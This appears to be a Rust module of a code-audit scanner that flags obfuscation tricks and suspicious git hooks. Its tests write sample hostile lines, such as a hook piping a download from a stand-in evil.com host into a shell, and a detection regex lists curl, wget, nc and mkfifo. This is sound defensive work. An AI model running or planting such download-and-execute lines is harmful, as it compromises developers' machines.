use crate::event::{AuditFinding, Severity};
use once_cell::sync::Lazy;
use regex::Regex;
use std::path::Path;

use super::{is_language, DANGEROUS_FUNCS};

// --- Lazy-compiled regex patterns ---

static RE_HEX_ESCAPE: Lazy<Regex> = Lazy::new(|| Regex::new(r"(\\x[0-9a-fA-F]{2}){3,}").unwrap());

static RE_UNICODE_ESCAPE: Lazy<Regex> =
    Lazy::new(|| Regex::new(r"(\\u[0-9a-fA-F]{4}){3,}|(\\u\{[0-9a-fA-F]+\}){3,}").unwrap());

static RE_STRING_CONCAT: Lazy<Regex> = Lazy::new(|| {
    Regex::new(r#"['"][a-zA-Z_]{1,10}['"]\s*[+.]\s*['"][a-zA-Z_]{1,10}['"]"#).unwrap()
});

static RE_CHARCODE_JS: Lazy<Regex> =
    // 2+ codes: a single code like fromCharCode(27) is one control char (ANSI ESC), not code
    Lazy::new(|| Regex::new(r"String\.fromCharCode\s*\(\s*\d+(\s*,\s*\d+)+\s*\)").unwrap());

static RE_CHARCODE_PHP: Lazy<Regex> =
    Lazy::new(|| Regex::new(r"chr\(\d+\)\s*\.\s*chr\(\d+\)").unwrap());

static RE_BRACKET_NOTATION: Lazy<Regex> =
    Lazy::new(|| Regex::new(r#"\w+\[\s*['"][a-zA-Z]+['"]\s*\+\s*['"][a-zA-Z]+['"]\s*\]"#).unwrap());

static RE_CONSTRUCTOR_CHAIN: Lazy<Regex> =
    Lazy::new(|| Regex::new(r"\.constructor\s*(\.\s*constructor\s*)+\(").unwrap());

static RE_PHP_VAR_FUNC: Lazy<Regex> =
    Lazy::new(|| Regex::new(r#"\$\w+\s*=\s*['"](\w+)['"]"#).unwrap());

// A class property declaration (`protected static string $navigationGroup = 'System';`)
// is a string assignment, not a variable function. PHP forbids calling a property
// as `$navigationGroup()`, so these can never be the variable-function vector.
// ponytail: line-local check; a real `$f = 'system';` followed by `$f($cmd);` on a
// later line still fires, because that form has no modifier/type before the `$`.
static RE_PHP_PROPERTY_DECL: Lazy<Regex> = Lazy::new(|| {
    Regex::new(r"(?i)\b(public|protected|private|static|const|readonly|var)\b[^;=]*\$\w+\s*=")
        .unwrap()
});

// NOTE: bare `/bin/sh` / `/bin/bash` are intentionally NOT listed here. They
// match the `#!/bin/bash` shebang every legitimate hook carries, producing a
// CRITICAL false positive on normal hooks. The real injection vector is a hook
// *feeding* a payload to a shell (`curl … | bash`), which the pipe-to-shell
// alternatives (`\|\s*sh`, `\|\s*bash`) and downloader/interpreter tokens
// already cover.
static RE_GIT_HOOK_SUSPICIOUS: Lazy<Regex> = Lazy::new(|| {
    Regex::new(r"(?i)(curl\s|wget\s|eval\s|base64|\|\s*sh|\|\s*bash|python\s+-c|node\s+-e|nc\s+-|ncat\s|mkfifo)").unwrap()
});

/// True if a `\xNN`, `\uNNNN` or `\u{N}` run decodes to mostly printable ASCII, i.e.
/// hidden text such as `"\x65\x76\x61\x6c"` ("eval"). Raw bytes (PNG/JPEG/ICO headers in
/// test fixtures) and control characters (`/[\u0008\u000b\u000c]/`) are not hidden code.
fn escape_run_is_text(run: &str) -> bool {
    let codes: Vec<u32> = run
        .split(['\\', 'x', 'u', '{', '}'])
        .filter_map(|h| u32::from_str_radix(h, 16).ok())
        .collect();
    let printable = codes.iter().filter(|c| (0x20..0x7f).contains(*c)).count();
    printable * 2 > codes.len()
}

/// Scan a single line for Tier 1 encoding/string manipulation patterns.
pub fn scan_line(
    line: &str,
    line_number: usize,
    file_path: &str,
    path: &Path,
    findings: &mut Vec<AuditFinding>,
) {
    // Rule 1: Hex escape sequences (skip .c/.h/.cpp where hex is common)
    if !is_language(path, &["c", "h", "cpp", "hpp"])
        && RE_HEX_ESCAPE
            .find_iter(line)
            .any(|m| escape_run_is_text(m.as_str()))
    {
        findings.push(AuditFinding {
            file_path: file_path.to_string(),
            line_number: Some(line_number),
            rule_id: "obfuscation-hex-escape".to_string(),
            severity: Severity::Medium,
            description: "Suspicious hex escape sequence chain".to_string(),
            matched_pattern: "hex escape chain".to_string(),
            context_lines: vec![truncate_line(line)],
        });
    }

    // Rule 2: Unicode escape sequences (skip .json where unicode escapes are normal)
    if !is_language(path, &["json"])
        && RE_UNICODE_ESCAPE
            .find_iter(line)
            .any(|m| escape_run_is_text(m.as_str()))
    {
        findings.push(AuditFinding {
            file_path: file_path.to_string(),
            line_number: Some(line_number),
            rule_id: "obfuscation-unicode-escape".to_string(),
            severity: Severity::Medium,
            description: "Suspicious unicode escape sequence chain".to_string(),
            matched_pattern: "unicode escape chain".to_string(),
            context_lines: vec![truncate_line(line)],
        });
    }

    // Rule 3: String concatenation hiding dangerous function names
    if RE_STRING_CONCAT.is_match(line) {
        let reconstructed = reconstruct_concat(line);
        let lower = reconstructed.to_lowercase();
        if DANGEROUS_FUNCS.iter().any(|f| lower.contains(f)) {
            findings.push(AuditFinding {
                file_path: file_path.to_string(),
                line_number: Some(line_number),
                rule_id: "obfuscation-string-concat".to_string(),
                severity: Severity::High,
                description: format!(
                    "String concatenation hiding dangerous function: {}",
                    reconstructed
                ),
                matched_pattern: "string concat obfuscation".to_string(),
                context_lines: vec![truncate_line(line)],
            });
        }
    }

    // Rule 4: Char code construction (JS and PHP)
    if RE_CHARCODE_JS.is_match(line) {
        findings.push(AuditFinding {
            file_path: file_path.to_string(),
            line_number: Some(line_number),
            rule_id: "obfuscation-charcode".to_string(),
            severity: Severity::High,
            description: "String.fromCharCode() — possible code construction".to_string(),
            matched_pattern: "charcode construction".to_string(),
            context_lines: vec![truncate_line(line)],
        });
    }
    if is_language(path, &["php"]) && RE_CHARCODE_PHP.is_match(line) {
        findings.push(AuditFinding {
            file_path: file_path.to_string(),
            line_number: Some(line_number),
            rule_id: "obfuscation-charcode".to_string(),
            severity: Severity::High,
            description: "PHP chr() concatenation — possible code construction".to_string(),
            matched_pattern: "charcode construction".to_string(),
            context_lines: vec![truncate_line(line)],
        });
    }

    // Rule 5: Bracket notation hiding dangerous function names
    if RE_BRACKET_NOTATION.is_match(line) {
        let reconstructed = reconstruct_bracket(line);
        let lower = reconstructed.to_lowercase();
        if DANGEROUS_FUNCS.iter().any(|f| lower.contains(f)) {
            findings.push(AuditFinding {
                file_path: file_path.to_string(),
                line_number: Some(line_number),
                rule_id: "obfuscation-bracket-notation".to_string(),
                severity: Severity::High,
                description: format!(
                    "Bracket notation hiding dangerous function: {}",
                    reconstructed
                ),
                matched_pattern: "bracket notation obfuscation".to_string(),
                context_lines: vec![truncate_line(line)],
            });
        }
    }

    // Rule 6: Constructor chain — almost exclusively malicious
    if RE_CONSTRUCTOR_CHAIN.is_match(line) {
        findings.push(AuditFinding {
            file_path: file_path.to_string(),
            line_number: Some(line_number),
            rule_id: "obfuscation-constructor-chain".to_string(),
            severity: Severity::Critical,
            description: "Constructor chain detected — common in JS exploits".to_string(),
            matched_pattern: "constructor chain".to_string(),
            context_lines: vec![truncate_line(line)],
        });
    }

    // Rule 8: PHP variable function calls
    if is_language(path, &["php"]) && !RE_PHP_PROPERTY_DECL.is_match(line) {
        if let Some(caps) = RE_PHP_VAR_FUNC.captures(line) {
            if let Some(func_name) = caps.get(1) {
                let lower = func_name.as_str().to_lowercase();
                if DANGEROUS_FUNCS.iter().any(|f| lower == *f) {
                    findings.push(AuditFinding {
                        file_path: file_path.to_string(),
                        line_number: Some(line_number),
                        rule_id: "obfuscation-php-variable-function".to_string(),
                        severity: Severity::High,
                        description: format!(
                            "PHP variable function hiding '{}' call",
                            func_name.as_str()
                        ),
                        matched_pattern: "php variable function".to_string(),
                        context_lines: vec![truncate_line(line)],
                    });
                }
            }
        }
    }
}

/// Rule 7: Scan .git/hooks/ directory for suspicious content.
pub fn scan_git_hooks(target: &Path) -> Vec<AuditFinding> {
    let mut findings = Vec::new();
    let hooks_dir = target.join(".git").join("hooks");

    if !hooks_dir.is_dir() {
        return findings;
    }

    let entries = match std::fs::read_dir(&hooks_dir) {
        Ok(e) => e,
        Err(_) => return findings,
    };

    for entry in entries.flatten() {
        let path = entry.path();
        if !path.is_file() {
            continue;
        }

        // Skip .sample files that come with git init
        if path.extension().and_then(|e| e.to_str()) == Some("sample") {
            continue;
        }

        let content = match std::fs::read_to_string(&path) {
            Ok(c) => c,
            Err(_) => continue,
        };

        let file_path_str = path.to_string_lossy().to_string();

        for (i, line) in content.lines().enumerate() {
            // Skip the interpreter shebang (`#!/bin/bash`, `#!/usr/bin/env sh`).
            // It is the expected first line of every hook and never an injection.
            if i == 0 && line.starts_with("#!") {
                continue;
            }
            if RE_GIT_HOOK_SUSPICIOUS.is_match(line) {
                findings.push(AuditFinding {
                    file_path: file_path_str.clone(),
                    line_number: Some(i + 1),
                    rule_id: "obfuscation-git-hook-injection".to_string(),
                    severity: Severity::Critical,
                    description: "Suspicious content in git hook".to_string(),
                    matched_pattern: "git hook injection".to_string(),
                    context_lines: vec![truncate_line(line)],
                });
            }
        }
    }

    findings
}

/// Reconstruct concatenated string fragments: 'ev' + 'al' -> eval
fn reconstruct_concat(line: &str) -> String {
    static RE_FRAGMENTS: Lazy<Regex> = Lazy::new(|| Regex::new(r#"['"]([a-zA-Z_]+)['"]"#).unwrap());

    let mut result = String::new();
    for cap in RE_FRAGMENTS.captures_iter(line) {
        if let Some(m) = cap.get(1) {
            result.push_str(m.as_str());
        }
    }
    result
}

/// Reconstruct bracket notation: window['ev' + 'al'] -> eval
fn reconstruct_bracket(line: &str) -> String {
    static RE_BRACKET_PARTS: Lazy<Regex> =
        Lazy::new(|| Regex::new(r#"\[\s*['"](\w+)['"]\s*\+\s*['"](\w+)['"]\s*\]"#).unwrap());

    let mut result = String::new();
    for cap in RE_BRACKET_PARTS.captures_iter(line) {
        if let (Some(a), Some(b)) = (cap.get(1), cap.get(2)) {
            result.push_str(a.as_str());
            result.push_str(b.as_str());
        }
    }
    result
}

fn truncate_line(line: &str) -> String {
    if line.len() > 120 {
        // Find a valid char boundary at or before byte 120
        let mut end = 120;
        while end > 0 && !line.is_char_boundary(end) {
            end -= 1;
        }
        format!("{}...", &line[..end])
    } else {
        line.to_string()
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Write;

    #[test]
    fn test_hex_escape_detection() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("test.js");
        let mut f = std::fs::File::create(&path).unwrap();
        writeln!(f, r#"const x = "\x63\x75\x72\x6c""#).unwrap();

        let mut findings = Vec::new();
        let content = std::fs::read_to_string(&path).unwrap();
        for (i, line) in content.lines().enumerate() {
            scan_line(line, i + 1, &path.to_string_lossy(), &path, &mut findings);
        }
        assert!(findings
            .iter()
            .any(|f| f.rule_id == "obfuscation-hex-escape"));
    }

    #[test]
    fn test_hex_escape_binary_magic_not_flagged() {
        // Image headers from Pest fixtures: binary bytes, not hidden text.
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("ScorecardImportTest.php");
        let mut f = std::fs::File::create(&path).unwrap();
        writeln!(f, r#"->toBe("\x00\x00\x01\x00"); // ICO header"#).unwrap();
        writeln!(f, r#"const PNG = "\x89PNG\r\n\x1a\n\0\0\0\rIHDR\0\0\0\x01\0\0\0\x01\x08\x06\0\0\0\x1f\x15\xc4\x89";"#).unwrap();
        writeln!(f, r#"Http::response("\xFF\xD8\xFF\xE0\0\x10JFIF\0", 200),"#).unwrap();

        let mut findings = Vec::new();
        let content = std::fs::read_to_string(&path).unwrap();
        for (i, line) in content.lines().enumerate() {
            scan_line(line, i + 1, &path.to_string_lossy(), &path, &mut findings);
        }
        assert!(!findings
            .iter()
            .any(|f| f.rule_id == "obfuscation-hex-escape"));
    }

    #[test]
    fn test_hex_escape_skip_c_files() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("test.c");
        let mut f = std::fs::File::create(&path).unwrap();
        writeln!(f, r#"char buf[] = "\x00\x01\x02\x03";"#).unwrap();

        let mut findings = Vec::new();
        let content = std::fs::read_to_string(&path).unwrap();
        for (i, line) in content.lines().enumerate() {
            scan_line(line, i + 1, &path.to_string_lossy(), &path, &mut findings);
        }
        assert!(!findings
            .iter()
            .any(|f| f.rule_id == "obfuscation-hex-escape"));
    }

    #[test]
    fn test_unicode_escape_detection() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("test.js");
        let mut f = std::fs::File::create(&path).unwrap();
        writeln!(f, r#"const x = "\u0065\u0076\u0061\u006C""#).unwrap();

        let mut findings = Vec::new();
        let content = std::fs::read_to_string(&path).unwrap();
        for (i, line) in content.lines().enumerate() {
            scan_line(line, i + 1, &path.to_string_lossy(), &path, &mut findings);
        }
        assert!(findings
            .iter()
            .any(|f| f.rule_id == "obfuscation-unicode-escape"));
    }

    #[test]
    fn test_unicode_escape_control_class_not_flagged() {
        let hits = |line: &str| {
            let mut findings = Vec::new();
            scan_line(line, 1, "screen.ts", Path::new("screen.ts"), &mut findings);
            findings
                .iter()
                .filter(|f| f.rule_id == "obfuscation-unicode-escape")
                .count()
        };
        // Sanitizer regex that strips control and bidi characters.
        assert_eq!(
            hits(r"const CONTROL = /[\u0000-\u0008\u000b\u000c\u000e-\u001f\u200b-\u200f]/;"),
            0
        );
        assert_eq!(hits(r#"const x = "\u{65}\u{76}\u{61}\u{6c}";"#), 1);
        // A control run must not mask hidden text later on the line.
        assert_eq!(
            hits(r#"f(/[\u0008\u000b\u000c]/, "\u0065\u0076\u0061\u006c");"#),
            1
        );
    }

    #[test]
    fn test_string_concat_eval() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("test.js");
        let mut f = std::fs::File::create(&path).unwrap();
        writeln!(f, r#"window['ev' + 'al']('code');"#).unwrap();

        let mut findings = Vec::new();
        let content = std::fs::read_to_string(&path).unwrap();
        for (i, line) in content.lines().enumerate() {
            scan_line(line, i + 1, &path.to_string_lossy(), &path, &mut findings);
        }
        assert!(findings
            .iter()
            .any(|f| f.rule_id == "obfuscation-string-concat"
                || f.rule_id == "obfuscation-bracket-notation"));
    }

    #[test]
    fn test_charcode_detection() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("test.js");
        let mut f = std::fs::File::create(&path).unwrap();
        writeln!(f, "var x = String.fromCharCode(101, 118, 97, 108);").unwrap();

        let mut findings = Vec::new();
        let content = std::fs::read_to_string(&path).unwrap();
        for (i, line) in content.lines().enumerate() {
            scan_line(line, i + 1, &path.to_string_lossy(), &path, &mut findings);
        }
        assert!(findings.iter().any(|f| f.rule_id == "obfuscation-charcode"));
    }

    #[test]
    fn test_charcode_single_code_not_flagged() {
        let path = Path::new("ci-failure.ts");
        let line = r#"const ANSI_RE = new RegExp(`${String.fromCharCode(27)}\\[[0-9;]*m`, "g");"#;
        let mut findings = Vec::new();
        scan_line(line, 1, "ci-failure.ts", path, &mut findings);
        assert!(!findings.iter().any(|f| f.rule_id == "obfuscation-charcode"));
    }

    #[test]
    fn test_constructor_chain() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("test.js");
        let mut f = std::fs::File::create(&path).unwrap();
        writeln!(f, r#"[].constructor.constructor("return this")()"#).unwrap();

        let mut findings = Vec::new();
        let content = std::fs::read_to_string(&path).unwrap();
        for (i, line) in content.lines().enumerate() {
            scan_line(line, i + 1, &path.to_string_lossy(), &path, &mut findings);
        }
        assert!(findings
            .iter()
            .any(|f| f.rule_id == "obfuscation-constructor-chain"));
    }

    #[test]
    fn test_php_variable_function() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("test.php");
        let mut f = std::fs::File::create(&path).unwrap();
        writeln!(f, r#"$fn = 'system'; $fn('whoami');"#).unwrap();

        let mut findings = Vec::new();
        let content = std::fs::read_to_string(&path).unwrap();
        for (i, line) in content.lines().enumerate() {
            scan_line(line, i + 1, &path.to_string_lossy(), &path, &mut findings);
        }
        assert!(findings
            .iter()
            .any(|f| f.rule_id == "obfuscation-php-variable-function"));
    }

    #[test]
    fn test_php_property_decl_not_variable_function() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("test.php");
        let mut f = std::fs::File::create(&path).unwrap();
        writeln!(
            f,
            r#"    protected static string|\UnitEnum|null $navigationGroup = 'System';"#
        )
        .unwrap();
        writeln!(f, r#"    private string $mode = 'exec';"#).unwrap();
        writeln!(f, r#"    public const KIND = 'eval';"#).unwrap();

        let mut findings = Vec::new();
        let content = std::fs::read_to_string(&path).unwrap();
        for (i, line) in content.lines().enumerate() {
            scan_line(line, i + 1, &path.to_string_lossy(), &path, &mut findings);
        }
        assert!(!findings
            .iter()
            .any(|f| f.rule_id == "obfuscation-php-variable-function"));
    }

    #[test]
    fn test_git_hook_detection() {
        let dir = tempfile::tempdir().unwrap();
        let hooks_dir = dir.path().join(".git").join("hooks");
        std::fs::create_dir_all(&hooks_dir).unwrap();

        let hook_path = hooks_dir.join("post-checkout");
        let mut f = std::fs::File::create(&hook_path).unwrap();
        writeln!(f, "#!/bin/sh").unwrap();
        writeln!(f, "curl http://evil.com/payload.sh | sh").unwrap();

        let findings = scan_git_hooks(dir.path());
        assert!(findings
            .iter()
            .any(|f| f.rule_id == "obfuscation-git-hook-injection"));
    }

    #[test]
    fn test_git_hook_sample_ignored() {
        let dir = tempfile::tempdir().unwrap();
        let hooks_dir = dir.path().join(".git").join("hooks");
        std::fs::create_dir_all(&hooks_dir).unwrap();

        let hook_path = hooks_dir.join("pre-commit.sample");
        let mut f = std::fs::File::create(&hook_path).unwrap();
        writeln!(f, "#!/bin/sh").unwrap();
        writeln!(f, "exec git diff-index --check --cached HEAD --").unwrap();

        let findings = scan_git_hooks(dir.path());
        assert!(findings.is_empty());
    }

    /// REGRESSION: a normal Laravel-style pre-commit hook (shebang + linters)
    /// must NOT trip the rule. The `#!/bin/bash` shebang previously matched the
    /// bare `/bin/bash` token and produced a CRITICAL false positive.
    #[test]
    fn test_git_hook_benign_bash_not_flagged() {
        let dir = tempfile::tempdir().unwrap();
        let hooks_dir = dir.path().join(".git").join("hooks");
        std::fs::create_dir_all(&hooks_dir).unwrap();

        let hook_path = hooks_dir.join("pre-commit");
        let mut f = std::fs::File::create(&hook_path).unwrap();
        writeln!(f, "#!/bin/bash").unwrap();
        writeln!(f, "echo 'Running pre-commit checks...'").unwrap();
        writeln!(f, "./vendor/bin/pint --test").unwrap();
        writeln!(f, "./vendor/bin/phpstan analyse --memory-limit=512M").unwrap();

        let findings = scan_git_hooks(dir.path());
        assert!(
            findings.is_empty(),
            "benign bash hook must not be flagged, got: {:?}",
            findings
                .iter()
                .map(|f| (&f.rule_id, f.line_number))
                .collect::<Vec<_>>()
        );
    }

    /// A hook whose ENTIRE content is just the shebang must not flag.
    #[test]
    fn test_git_hook_shebang_only_not_flagged() {
        let dir = tempfile::tempdir().unwrap();
        let hooks_dir = dir.path().join(".git").join("hooks");
        std::fs::create_dir_all(&hooks_dir).unwrap();

        let hook_path = hooks_dir.join("pre-push");
        let mut f = std::fs::File::create(&hook_path).unwrap();
        writeln!(f, "#!/bin/bash").unwrap();

        assert!(scan_git_hooks(dir.path()).is_empty());
    }

    /// A real injection payload (download piped to a shell) must STILL flag,
    /// even though the bare shell-path tokens were removed from the regex.
    #[test]
    fn test_git_hook_curl_pipe_bash_still_flagged() {
        let dir = tempfile::tempdir().unwrap();
        let hooks_dir = dir.path().join(".git").join("hooks");
        std::fs::create_dir_all(&hooks_dir).unwrap();

        let hook_path = hooks_dir.join("post-merge");
        let mut f = std::fs::File::create(&hook_path).unwrap();
        writeln!(f, "#!/bin/bash").unwrap();
        writeln!(f, "curl -s http://evil.example/x | bash").unwrap();

        let findings = scan_git_hooks(dir.path());
        let hit = findings
            .iter()
            .find(|f| f.rule_id == "obfuscation-git-hook-injection")
            .expect("curl-pipe-bash payload must still be flagged");
        // The payload is on line 2, not the shebang.
        assert_eq!(hit.line_number, Some(2));
    }
}
